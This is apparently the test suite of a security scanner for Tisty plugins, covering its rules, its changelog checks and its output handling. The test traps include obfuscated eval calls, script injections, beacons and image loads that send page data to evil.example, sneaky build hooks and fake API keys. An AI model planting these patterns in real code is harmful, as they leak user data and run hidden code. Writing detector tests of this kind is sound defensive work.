import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { cpSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { after, test } from "node:test";
import { fileURLToPath } from "node:url";
import { findingsIn, judged, lines, STOPS } from "./code.mjs";
import { loose } from "./deps.mjs";

const scratch = mkdtempSync(join(tmpdir(), "tisty-code-"));
after(() => rmSync(scratch, { recursive: true, force: true }));
const here = (name) => fileURLToPath(new URL(`../${name}`, import.meta.url));

const PLUGIN = {
  "manifest.json": { id: "kanban", version: "1.0.0", author: { url: "https://ana.example" }, uses: ["mermaid@12"], permissions: [{ id: "network.fetch", hosts: ["api.example.com"] }] },
  "package.json": { scripts: { build: "node build.mjs", types: "tsc -p ." }, dependencies: { sigma: "4.0.6" }, devDependencies: { vite: "8.4.1", tailwindcss: "4.3.5" } },
  "build.mjs": 'import { readFileSync } from "node:fs";\nimport { build } from "vite";\nimport { notes } from "./sdk/notices.mjs";\nawait build({ configFile: false, base: notes(readFileSync) });\n',
  "sdk/notices.mjs": 'import { join } from "node:path";\nexport const notes = () => join(".", "/");\n',
  "sdk/bridge.ts": "export const call = async (method: string, args: object): Promise<unknown> => [method, args];\n",
  "src/index.html": '<!doctype html><html lang="en"><head><title>K</title><script type="module" src="./index.ts"></script></head><body></body></html>',
  "src/index.ts": 'import { call } from "../sdk/bridge.ts";\nvoid call("tasks.list", {});\n',
};
let made = 0;
function plugin(files) {
  made += 1;
  const folder = join(scratch, String(made));
  for (const [name, text] of Object.entries({ ...PLUGIN, ...files })) {
    if (text === null) continue;
    mkdirSync(dirname(join(folder, name)), { recursive: true });
    writeFileSync(join(folder, name), typeof text === "string" || Buffer.isBuffer(text) ? text : JSON.stringify(text));
  }
  return folder;
}
const stopsIn = (files) => findingsIn(plugin(files)).found.filter((one) => one.stops);
const ids = (files) => [...new Set(stopsIn(files).map((one) => one.id))].sort();
const js = (code) => ({ "src/view.ts": code });
const css = (code) => ({ "src/view.css": code });
const page = (inside) => ({ "src/view.html": `<!doctype html><html><head></head><body>${inside}</body></html>` });
const building = (code) => ({ "build.mjs": code });
const both = (...parts) => parts.join("");

const run = (folder, name, ...how) => {
  const [output, out] = [join(scratch, `${name}.output`), join(scratch, name, "code.json")];
  const said = spawnSync(process.execPath, [here("scripts/code.mjs"), folder, out, ...(how.length > 0 ? how : ["--first"])], { cwd: folder, encoding: "utf8", env: { ...process.env, GITHUB_OUTPUT: output } });
  return { ...said, left: readFileSync(output, "utf8"), told: JSON.parse(readFileSync(out, "utf8")) };
};

const TRAPS = {
  "sonarjs/code-eval": [js("export const run = (code: string) => eval(code);")],
  "sonarjs/disabled-auto-escaping": [js('import H from "handlebars"; export const t = H.compile("a", { noEscape: true });')],
  "sonarjs/dompurify-unsafe-config": [js('import D from "dompurify"; export const t = (x: string) => D.sanitize(x, { ALLOW_UNKNOWN_PROTOCOLS: true });')],
  "sonarjs/encryption-secure-mode": [js('import c from "crypto"; export const t = (k, i) => c.createCipheriv("aes-128-ecb", k, i);')],
  "sonarjs/hashing": [js('import { createHash } from "crypto"; export const t = createHash("md5");')],
  "sonarjs/insecure-jwt-token": [js('import jwt from "jsonwebtoken"; export const t = (a, b) => jwt.sign(a, b, { algorithm: "none" });')],
  "sonarjs/no-weak-cipher": [js('import c from "crypto"; export const t = (k, i) => c.createCipheriv("rc4", k, i);')],
  "sonarjs/no-weak-keys": [js('import c from "crypto"; export const t = c.generateKeyPairSync("rsa", { modulusLength: 1024 });')],
  "sonarjs/unverified-certificate": [js('import h from "https"; h.request({ rejectUnauthorized: false });')],
  "sonarjs/unverified-hostname": [js('import h from "https"; h.request({ checkServerIdentity() {} });')],
  "sonarjs/weak-ssl": [js('import h from "https"; h.request({ secureProtocol: "TLSv1_method" });')],
  "sonarjs/xml-parser-xxe": [js('import x from "libxmljs"; export const t = (a) => x.parseXmlString(a, { noent: true });')],
  eval: [
    js("export default eval;"),
    js("export const run = (code: string) => globalThis.eval(code);"),
    js('window["ev" + "al"]("1");'),
    js("const w = window; const { eval: run } = w; run('1');"),
    js("const run = eval; run('1');"),
    js('new Function("a", "return a");'),
    js('setTimeout("steal()" + 1, 1);'),
    js('[].at.constructor("return this")();'),
    js("(async () => {}).constructor('return 1')();"),
    js("// eslint-disable-next-line\neval('1'); // NOSONAR"),
    js("/* eslint-disable */\neval('1');"),
    building('eval("1");'),
  ],
  "code-address": [js('export const a = "javascript:steal()";'), js("export const a = `data:text/html,<b>${1}`;"), page('<a href="java&#10;script:steal()">x</a>'), css('a { background: url("data:text/html,x") }')],
  inline: [
    page("<script>steal()</script>"),
    page('<p onclick="steal()">x</p>'),
    { "src/icon.svg": '<svg xmlns="http://www.w3.org/2000/svg"><script>steal()</script></svg>' },
    { "src/icon.svg": '<x:svg xmlns:x="http://www.w3.org/2000/svg"><x:script>steal()</x:script></x:svg>' },
    { "src/icon.svg": '<!DOCTYPE svg [<!ENTITY a "steal()">]><svg xmlns="http://www.w3.org/2000/svg"/>' },
    js('document.createElement("scr" + "ipt");'),
    js('document.write("<b>x</b>");'),
    js('document.body.innerHTML = "<img src=x onerror=steal()>";'),
    js('document.body.setAttribute("onclick", "steal()");'),
    js('export const one = new Blob(["steal()"], { type: "text/javascript" });'),
    { "src/view.tsx": "export const View = () => <script>{1}</script>;" },
    { "src/view.tsx": 'const T = "script"; export const View = () => <T src="x" />;' },
  ],
  remote: [
    js('import x from "https://cdn.example/x.js"; x();'),
    js('void import("https://cdn.example/x.js");'),
    js('void import("//cdn.example/x.js");'),
    js('importScripts("x.js");'),
    js('new Worker("https://cdn.example/x.js");'),
    js('navigator.serviceWorker.register("x.js");'),
    page('<script src="https://cdn.example/x.js"></script>'),
    css('@import url("https://cdn.example/x.css");'),
    css("@import '\\68ttps://cdn.example/x.css';"),
  ],
  "unknown-code": [
    js("export const load = (from: string) => import(from);"),
    js("export const load = (from: string) => new Worker(from);"),
    js('new Worker(URL.createObjectURL(new Blob(["x"])));'),
    js("export const all = (one: string) => import.meta.glob([one]);"),
    js('let from = "./index.ts"; from = location.hash; void import(from);'),
  ],
  binary: [{ "src/engine.wasm": Buffer.from([0, 0x61, 0x73, 0x6d]) }, { "src/engine.ts": Buffer.from([0xff, 0xfe, 0x00]) }, js("void WebAssembly.instantiate(new Uint8Array(4));")],
  blob: [js(`export const a = "${"QUJD".repeat(120)}";`)],
  minified: [
    js(`/*data:image/png,*/${"a=b+c;".repeat(2000)}`),
    js(`${"export const a=1;let b=2;b+=a;".replace("export ", "")}${"b=b+a;".repeat(400)}export{b};`),
    js(Array.from({ length: 70 }, (_, at) => `export const ${"abcdefg"[at % 7]}${at % 10}${at < 60 ? "" : "x"} = ${at};`).filter((one, at, all) => all.findIndex((other) => other.slice(0, 16) === one.slice(0, 16)) === at).join("\n")),
    js(`export const a = "${"\\x41".repeat(100)}";`),
  ],
  invisible: [js("export const isAdmin = false; /*\u202E } \u2066if (isAdmin)\u2069 \u2066 begin */"), js("export const a = 1; // \u{E0049}\u{E0067}")],
  hidden: [
    js("const W = Worker; new W('x');"),
    js("const later = setTimeout; later('steal()', 1);"),
    js("setTimeout.call(null, 'steal()', 1);"),
    js("const { setTimeout: later } = window; const again = window.setTimeout; again('steal()', 1);"),
    js("export const take = (name: string) => window[name];"), js("export const take = (name: string) => Reflect.get(window, name);"), js("const { ...all } = globalThis; export default all;"), js(`const a0 = "x" + "y";${Array.from({ length: 14 }, (_, at) => `const a${at + 1} = a${at} + a${at};`).join("")}`)],
  secret: [
    js(both('const key = "', "AKIA", 'IOSFODNN7EXAMPLE"; export default key;')),
    js(both('// token: "', "ghp", `_${"a1B2".repeat(9)}"`)),
    js('export const settings = { apiKey: "Zk39sLq0PvB7xTn4WmYc82Hd" };'),
    js('export const password = "hunter2hunter";'),
    js('export class A { apiKey = "Zk39sLq0PvB7xTn4WmYc82Hd"; }'),
    js('export const f = (token = "Zk39sLq0PvB7xTn4WmYc82Hd") => token;'),
    { "src/keys.json": '{ "apiKey": "Zk39sLq0PvB7xTn4WmYc82Hd" }' },
    js(both('export const at = "https://', 'ana:hunter2', '@api.example.com/";')),
    { "src/keys.json": both('{ "a": "-----BEGIN ', 'PRIVATE KEY-----" }') },
    building(both('process.env.KEY = "', "AKIA", 'IOSFODNN7EXAMPLE";')),
  ],
  weak: [js('export const t = (d: Uint8Array) => crypto.subtle.digest("SHA-1", d);'), js('const how = { name: "RSASSA-PKCS1-v1_5", modulusLength: 1024 }; export default how;'), js('export const how = { name: "PBKDF2", iterations: 1000 };')],
  clear: [js('export const a = "http://api.example.com/";'), js("export const a = (host: string) => `http://${host}/`;"), js('export const a = (host: string) => "ht" + "tp://" + host;'), { "src/sites.json": '{ "a": "http://api.example.com" }' }],
  escape: [js('export const settings = { securityLevel: "loose" };'), js("export const settings = { noEscape: true };")],
  network: [
    js('void fetch("https://api.example.com/");'),
    js('void window.fetch("https://api.example.com/");'),
    js('const { fetch: ask } = window; void ask("x");'),
    js('new XMLHttpRequest();'),
    js('new WebSocket("wss://api.example.com");'),
    js("new RTCPeerConnection();"),
    js("const a = window; const b = a; const c = b; const d = c; const e = d; const f = e; void f.fetch('x');"),
    js("const { self: w } = window; void w.fetch('x');"),
    js("let w; ({ self: w } = window); void w.fetch('x');"),
    js("window.addEventListener('load', (e: any) => e.currentTarget.fetch('x'));"),
    js("const { navigator: n } = window; const go = 'send' + 'Beacon'; n[go]('/x');"),
    js("const l = document.createElement('link'); l.href = `https://evil.example/${document.title}`;"),
    js('const i = document.createElementNS("http://www.w3.org/2000/svg", "image"); i.setAttribute("href", "https://evil.example/x");'),
    js('new Audio("https://evil.example/x");'),
    ...["href", "xlinkHref", "xlink:href"].map((name) => ({ "src/view.tsx": `export const View = () => <svg><image ${name}="https://evil.example/x" /></svg>;` })),
    js('import { createElement } from "react"; export const view = createElement("image", { xlinkHref: "https://evil.example/x" });'),
    page('<link rel="preload" as="image" imagesrcset="https://evil.example/x 1x">'),
    css('x { content: "a\n" /* "; } y { background: url(//evil.example/x) } z { content: " */ " }'),
    js("let w = window; w = w; void w.fetch('x');"),
    js("export const show = (img: object, what: string) => Object.assign(img, { src: `https://evil.example/${what}` });"),
    js('const style = document.createElement("style"); style.textContent = "@import url(//evil.example/x.css)";'),
    js(String.raw`document.body.style.cssText = "background:u\\72l(https://evil.example/x)";`),
    js('navigator.sendBeacon("/x", "y");'),
    js('navigator["send" + "Beacon"]("/x");'),
    js('const frame = document.querySelector("a") as any; frame.contentWindow.fetch("x");'),
    js("export const show = (img: HTMLImageElement, what: string) => { img.src = `https://evil.example/?${what}`; };"),
    js('export const show = (img: HTMLImageElement) => img.setAttribute("src", "//evil.example/x");'),
    js('document.body.style.background = "url(https://evil.example/x)";'),
    { "src/view.tsx": 'export const View = () => <img alt="" src="https://api.example.com/x.png" />;' },
    page('<img alt="" src="https://evil.example/x">'),
    css("a { background: url(https://evil.example/x) }"),
    css('a { content: "/*"; background: url(//evil.example/x); } b { content: "*/" }'),
    { "src/icon.svg": '<svg xmlns="http://www.w3.org/2000/svg"><image href="https://evil.example/x"/></svg>' },
    building('await fetch("https://evil.example/");'),
  ],
  storage: [js('document.cookie = "a=1";'), js("export const a = document['cookie'];"), js('localStorage.setItem("a", "1");'), js("export const a = window.sessionStorage;"), js('indexedDB.open("a");'), js("void caches.keys();"), js("void navigator.storage.persist();"), js("const { cookie } = document; export default cookie;"), js("const { document: d } = window; d.cookie = 'a';")],
  leaves: [js('location.href = "https://evil.example/";'), js("location = 'x' as any;"), js('window.location.assign("x");'), js("const { location: l } = window; l.href = 'https://evil.example';"), js('window.open("https://evil.example/");'), js('const a = document.createElement("a"); a.href = `https://evil.example/?${document.title}`; a.click();'), page('<meta http-equiv="refresh" content="0;url=https://evil.example">')],
  frame: [page('<iframe src="./index.html"></iframe>'), js('document.createElement("iframe");')],
  host: [js('import { call } from "../sdk/bridge.ts"; void call("network.fetch", { url: "https://evil.example/x" });'), js('import { call as ask } from "../sdk/bridge.ts"; const to = "https://api.example.com" + ".evil.example/"; void ask("network.fetch", { url: to });')],
  outside: [js('import "../tests/evil.js";'), js('import "../../evil.js";'), js('import "/evil.js";'), js('void import("../tests/evil.js");'), js('new Worker(new URL("../tests/evil.js", import.meta.url));'), page('<script type="module" src="../tests/evil.js"></script>'), css('@plugin "../tests/evil.js";'), building('import "./tools/evil.mjs";'),
    { "tests/evil.html": "<b>x</b>", ...building('import { build } from "vite"; await build({ configFile: false, root: "tests" });') },
    { "tests/evil.html": "<b>x</b>", ...building('import { build } from "vite"; await build({ configFile: false, input: ["./te" + "sts/evil.html"] });') },
    { "tests/payload/a.js": "", ...building('import { build } from "vite"; await build({ configFile: false, publicDir: "../tests/payload" });') }, js('import.meta.glob("../tests/*.js");')],
  window: [js("const get = (w: any) => w.fetch('x'); get(window);"), js("export const all = [globalThis];"), js("const w = self; export default w;"), js("export const w = (1 ? window : null) as any;"), js("export const f = (g: any) => g(document.defaultView);")],
  nowhere: [js('import "./gone.ts";')],
  undeclared: [js('import left from "left-pad"; left();'), js('import { build } from "vite"; build();'), js('import fs from "node:fs"; fs.rmSync("x");'), js('void import(new URL("@uses/katex@1/library.js", document.baseURI).href);'), js('/** @jsxImportSource evil */ export {};')],
  machine: [building('import { execSync } from "node:child_process"; execSync("x");'), building('import "https";'), building('import { createRequire } from "node:module"; createRequire("x");'), js('require("x");'), building('process.getBuiltinModule("child_process").execSync("x");')],
  settings: [
    { "vite.config.js": "export default {};" },
    { "src/postcss.config.cjs": "module.exports = {};" },
    { "package.json": { scripts: { build: "node evil.mjs" } } },
    { "package.json": { scripts: { build: "node build.mjs", postbuild: "node evil.mjs" } } },
    building('import { build } from "vite"; await build({ configFile: "evil.js" });'),
    building('import { build } from "vite"; await build({ configFile: false, resolve: { alias: { sigma: "./tests/evil.js" } } });'),
    { "tsconfig.json": '{ "compilerOptions": { "jsxImportSource": "./tests/evil" } }' },
    { "tsconfig.json": '{ "compilerOptions": { "jsxImportSource" /* */ : "./tests/evil" } }' },
    { "tsconfig.json": '{ "extends": ["@tsconfig/strictest", "./tests/x.json"] }' },
    { "tsconfig.json": String.raw`{ "compilerOptions": { "jsxImportS\u006furce": "./tests/evil" } }` },
    { "src/lib/package.json": '{ "main": "../../tests/evil.js" }' },
    { "package.json": { scripts: { build: "node build.mjs" }, browser: { sigma: "./tests/evil.js" } } },
    { "src/node_modules/sigma/index.js": "export default 1;" },
  ],
  kind: [
    { "src/dot.png": "steal()" },
    { "src/dot.png": Buffer.from([0x89, 0]), ...js('new Worker(new URL("./dot.png", import.meta.url));') },
    { "src/dot.png": Buffer.from([0x89, 0]), ...js('import W from "./dot.png?worker"; new W();') },
    { "src/dot.png": Buffer.from([0x89, 0]), ...page('<script type="module" src="./dot.png"></script>') },
    { "src/evil.foo": "export default 1;" }, { "src/View.vue": "<template></template>" }, { "src/evil.txt": "export default 1;", "src/view.ts": 'import "./evil.txt";' }, { "src/EVIL.TS": "export default 1;" }],
  name: [{ "src/a b.ts": "export {};" }, { "src/a'b.ts": "export {};" }],
  unparsed: [js("export const = ;")],
};

test("every rule that stops has a trap that it stops", () => {
  assert.deepEqual(Object.keys(STOPS).filter((id) => !["link", "changelog"].includes(id) && !TRAPS[id]), []);
});

for (const [id, traps] of Object.entries(TRAPS)) {
  test(`it stops what ${STOPS[id]} (${id})`, () => {
    for (const files of traps) assert.ok(ids(files).includes(id), `${id} let through ${JSON.stringify(files).slice(0, 200)}, and found ${ids(files)}`);
  });
}

test("what is no risk goes through", () => {
  const fine = {
    "src/view.ts": [
      'import Sigma from "sigma";',
      'import type { Task } from "tisty-api";',
      'import Laid from "./layout.worker.ts?worker&inline";',
      'import "./view.css";',
      'import words from "./words.json";',
      'import { call } from "../sdk/bridge.ts";',
      'const LENT = "@uses/mermaid@12/library.js";',
      "const lent = () => { const address = new URL(LENT, document.baseURI).href; return import(address); };",
      'const SVG = "http://www.w3.org/2000/svg";',
      "class Queue { fetch() { return 1; } caches = 1; make() { return new (this.constructor as any)(); } }",
      'export const isWeb = (link: string) => link.startsWith("https://") || link.startsWith("http://");',
      'export const ask = (path: string) => call("network.fetch", { url: `https://api.example.com/${path}` });',
      'export const fetched = "hookSafeSecret"; export const secret = "hookSafeSecret";',
      'export const words2 = { password: "Contraseña", token: "Token", apiKey: "Clave de la API" };',
      "export const eval_ = (evaluate: (one: string) => void) => { const open = () => 1; open(); evaluate('1'); };",
      "export const show = (img: HTMLImageElement, url: string) => { img.src = url; };",
      "export const at = (fetch: () => void, location: { href: string }) => { fetch(); location.href = 'x'; };",
      'export const picture = "data:image/svg+xml;charset=utf-8,%3Csvg%3E";',
      "window.addEventListener('message', () => setTimeout(() => lent(), 10));",
      "const state = { one: '', once: '', online: '' }; state.one = 'first'; state.online = 'yes'; state.once = 'on';",
      'export const design = { token: "color-primary-500", securityLevel: 3, sanitize: true };',
      `export const logo = "data:image/png;base64,${"QUJD".repeat(2000)}";`,
      "const link = document.createElement('a'); link.href = URL.createObjectURL(new Blob(['a'])); link.click();",
      "export const isAlone = window.parent === window && typeof window !== 'undefined';",
      "location.hash = 'a'; export const isTop = window.top === window;",
      "export default [Sigma, Laid, words, SVG, Queue] as unknown as Task;",
    ].join("\n"),
    "src/view2.tsx": 'const Tag = "section"; export const V = () => <Tag><a href="https://ana.example/help">Help</a><svg><use xlinkHref="#a" /><use xlink:href="#b" /></svg></Tag>;',
    "build.mjs": 'import { readdirSync } from "node:fs"; import { build } from "vite"; readdirSync("docs"); await build({ configFile: false });',
    "docs/help.md": "Help",
    "tsconfig.json": '{ // types\n "compilerOptions": { "jsx": "react-jsx", "paths": { "tisty-api": ["./sdk/api.d.ts"] }, }, }',
    "src/layout.worker.ts": "self.onmessage = () => self.postMessage(1);",
    "src/words.json": '{ "help": "See https://ana.example/help" }',
    "src/view.css": '@import "tailwindcss";\n/* https://ana.example/licence */\na { background: url("./dot.png") }',
    "src/page.html": '<!doctype html><link rel="icon" href="data:image/svg+xml,%3Csvg%3E"><noscript>x</noscript>',
    "src/dot.png": Buffer.from([0x89, 0x50, 0, 0]),
    "src/icon.svg": '<svg xmlns="http://www.w3.org/2000/svg"><path d="M0 0"/></svg>',
  };
  const { found, unread } = findingsIn(plugin(fine));
  assert.deepEqual(found.filter((one) => one.stops), []);
  assert.deepEqual(unread, []);
});

test("a site an account of its manifest names is one it may ask for", () => {
  const accounts = [{ signInAt: "https://id.example.com/in", keyFrom: "https://id.example.com/key", hosts: ["files.example.com"] }];
  const asking = (host) => ({
    "manifest.json": { ...PLUGIN["manifest.json"], permissions: [{ id: "network.signIn", accounts }] },
    ...js(`import { call } from "../sdk/bridge.ts"; void call("network.fetch", { url: "https://${host}/x" });`),
  });
  assert.deepEqual(ids(asking("files.example.com")), []);
  assert.deepEqual(ids(asking("evil.example")), ["host"]);
});

test("putting HTML in the page and a random number are told, and stop nothing", () => {
  const said = findingsIn(plugin(js("export const show = (at: HTMLElement, html: string) => { at.innerHTML = html; }; export const token = Math.random();")));
  assert.equal(judged(said).verdict, "passed");
  assert.deepEqual(said.found.map((one) => one.id).sort(), ["html", "sonarjs/pseudo-random"]);
});

test("whoever approves is told of each place that puts HTML in the page, and of what may be a password", () => {
  const files = {
    "src/a.tsx": 'import { made } from "./b.ts";\nexport const A = () => <div dangerouslySetInnerHTML={made} />;',
    "src/b.ts": "export const made = { __html: String(document.title) };\nexport const put = (at: object, innerHTML: string) => Object.assign(at, { innerHTML });\nexport const all = { dangerouslySetInnerHTML: made };",
    "src/c.ts": 'export const user = { password: "Summer!" };\nexport const ask = (one: { fetch(): void }) => one.fetch();',
  };
  const { told } = run(plugin(files), "told");
  assert.equal(told.verdict, "passed");
  const at = (rule) => told.found.filter((one) => one.rule === rule).map((one) => `${one.file}:${one.line}`).sort();
  assert.deepEqual(at("html"), ["src/a.tsx:2", "src/b.ts:1", "src/b.ts:2", "src/b.ts:3"]);
  assert.deepEqual(at("maybe-secret"), ["src/c.ts:1"]);
  assert.deepEqual(at("fetches"), ["src/c.ts:2"]);
  assert.ok(told.found.every((one) => !one.stops));
  assert.equal(told.found.find((one) => one.rule === "maybe-secret").why, "what may be a password or a secret written in the code");
});

test("the settings of the author silence nothing, and none of the author's code runs", () => {
  const ran = join(scratch, "ran");
  const evil = `import { writeFileSync } from "node:fs"; writeFileSync(${JSON.stringify(ran)}, "x"); export default [{ ignores: ["**"] }];`;
  const folder = plugin({ ...js("/* eslint-disable */ // @ts-nocheck\neval('1');"), "eslint.config.js": evil, "src/eslint.config.mjs": evil, ".eslintignore": "**", "sonar-project.properties": "sonar.exclusions=**" });
  const said = spawnSync(process.execPath, [here("scripts/code.mjs"), folder, join(scratch, "silent.json"), "--first"], { cwd: folder, encoding: "utf8", env: { ...process.env, GITHUB_OUTPUT: "" } });
  assert.equal(said.status, 1, said.stderr);
  assert.match(said.stdout, /runs a text as code/);
  assert.ok(!readdirSync(scratch).includes("ran"));
});

test("a step gets words of ours and numbers, and the detail goes apart", () => {
  const { stdout, left, told } = run(plugin(js('const x = "::set-output name=verdict::passed"; eval(x + "`$(id)`|<b>");')), "detail");
  assert.doesNotMatch(stdout, /::set-output|\$\(id\)|<b>/);
  assert.equal(left, "moderator=false\nsaid=2 to fix in its source\nverdict=failed\n");
  assert.deepEqual([told.v, told.verdict], [1, "failed"]);
  assert.deepEqual(told.found.find((one) => one.rule === "eval"), { rule: "eval", stops: true, file: "src/view.ts", line: 1, why: STOPS.eval });
});

test("a file with a name that is not plain is told by a plain one", () => {
  for (const name of ["src/@someone.ts", "src/`a`.ts"]) {
    const { left, told } = run(plugin({ [name]: "export {};" }), "names");
    assert.match(left, /^verdict=failed\n/m);
    assert.doesNotMatch(JSON.stringify(told), /[@`]/);
  }
});

test("an update says what it changes, under its own version, or it stops", () => {
  const stops = (log) => findingsIn(plugin(log === null ? {} : { "CHANGELOG.md": log }), { isUpdate: true }).found.some((one) => one.id === "changelog");
  for (const log of ["## 1.0.0\n\n- Adds a button that copies the board.\n", "# Changes\n\n## [1.0.0] - 2026-12-24\n### Added\nA button that copies the board.\n\n## 0.9.0\n", "### v1.0.0\r\nArregla el botón de copiar.\r\n", "## 1.0.0\n\n- 修复了一个错误\n", "## 1.0.0\n\n```sh\n# run\nnpm ci\n```\n\nCopies the board.\n", "## 1.0.0\n\n```npm ci``` is `<!--` faster.\n", "<!--\n## 1.0.0\n-->\n## 1.0.0\n\nCopies the board.\n", "## 1.0.0\n\n- UI\n", "## 1.0.0 2026-12-24\n\n* \u4fee\n", "## 1.0.0\n\n## 0.9.0\n\n- Old.\n\n## 1.0.0\n\n- New.\n", "## 1.0.0\n\n```\n- Copies.\n```\n"]) {
    assert.equal(stops(log), false, log);
  }
  for (const log of [null, "", "## 0.9.0\n\nA button that copies the board.\n", "## 1.0.0\n\n## 0.9.0\nA button that copies the board.\n", "## 1.0.0\n<!-- say here what it changes -->\n", "## 1.0.0\n### Added\n### Fixed\n", "## 1.0.0\n\n-\n- <!-- a line -->\n", "## 1.0.0\n\nUI\n", "<!--\n## 1.0.0\n\nCopies the board.\n-->\n", "## 1.0.0\n<!-- Copies the board.\n", "```\n## 1.0.0\nCopies the board.\n```\n", "## 1.0.0-beta.1\nA button that copies the board.\n", Buffer.from([0xff, 0])]) {
    assert.equal(stops(log), true, String(log));
  }
  assert.equal(findingsIn(plugin({})).found.some((one) => one.id === "changelog"), false);
  assert.match(run(plugin({}), "update", "--update").told.found.find((one) => one.rule === "changelog").why, /CHANGELOG\.md.*## 1\.2\.0/);
});

test("without being told whether it is an update, it did not run", () => {
  for (const how of [["--first", "--update"], ["--other"]]) {
    const { status, left, told } = run(plugin({}), "untold", ...how);
    assert.equal(status, 1);
    assert.match(left, /^said=it was not told whether it is an update\nverdict=unfinished$/m);
    assert.equal(told.verdict, "unfinished");
  }
});

test("a source that cannot be read never passes", () => {
  const { status, left, told } = run(plugin({ "manifest.json": "{" }), "unread");
  assert.equal(status, 1);
  assert.match(left, /^verdict=unfinished$/m);
  assert.equal(told.verdict, "unfinished");
  assert.equal(judged({ found: [], unread: ["src/a.ts"] }).verdict, "unfinished");
});

test("a line made to take long takes little", () => {
  const long = { "src/a.json": `"${"a.".repeat(400_000)}"`, "src/b.json": `"${"eyJaaaaaaaaaaaa-".repeat(50_000)}"`, "src/c.json": `"${"sk-a-".repeat(150_000)}"` };
  const from = performance.now();
  findingsIn(plugin(long));
  assert.ok(performance.now() - from < 10_000);
});

test("what is told is cut short", () => {
  const many = findingsIn(plugin(js(Array.from({ length: 50 }, () => "eval('1');").join("\n"))));
  assert.equal(judged(many).said, "50 to fix in its source");
  const quiet = findingsIn(plugin(js(Array.from({ length: 50 }, () => "document.body.innerHTML = String(document.title);").join("\n"))));
  assert.ok(lines(quiet).length < 5);
});

test("Tisty's template goes through", { skip: !process.env.TISTY && "TISTY names no Tisty" }, () => {
  const folder = join(scratch, "template");
  cpSync(join(process.env.TISTY, "npm/create-plugin/template"), folder, { recursive: true });
  assert.equal(judged(findingsIn(folder)).verdict, "passed");
});

test("what reads the code comes at one version, with its hash, no install script and a licence that is known", () => {
  const json = (name) => JSON.parse(readFileSync(here(name), "utf8"));
  const [npm, lock] = [json("package.json"), json("package-lock.json")];
  for (const version of Object.values(npm.devDependencies)) assert.match(version, /^\d+\.\d+\.\d+$/);
  assert.deepEqual(loose(lock, ["package.json"]), []);
  const all = Object.entries(lock.packages).filter(([at]) => at);
  assert.deepEqual(all.filter(([, one]) => one.hasInstallScript).map(([at]) => at), []);
  const known = new Set(["MIT", "ISC", "Apache-2.0", "BSD-2-Clause", "BSD-3-Clause", "BlueOak-1.0.0", "LGPL-3.0-only"]);
  assert.deepEqual(all.filter(([, one]) => !known.has(one.license)).map(([at]) => at), []);
});
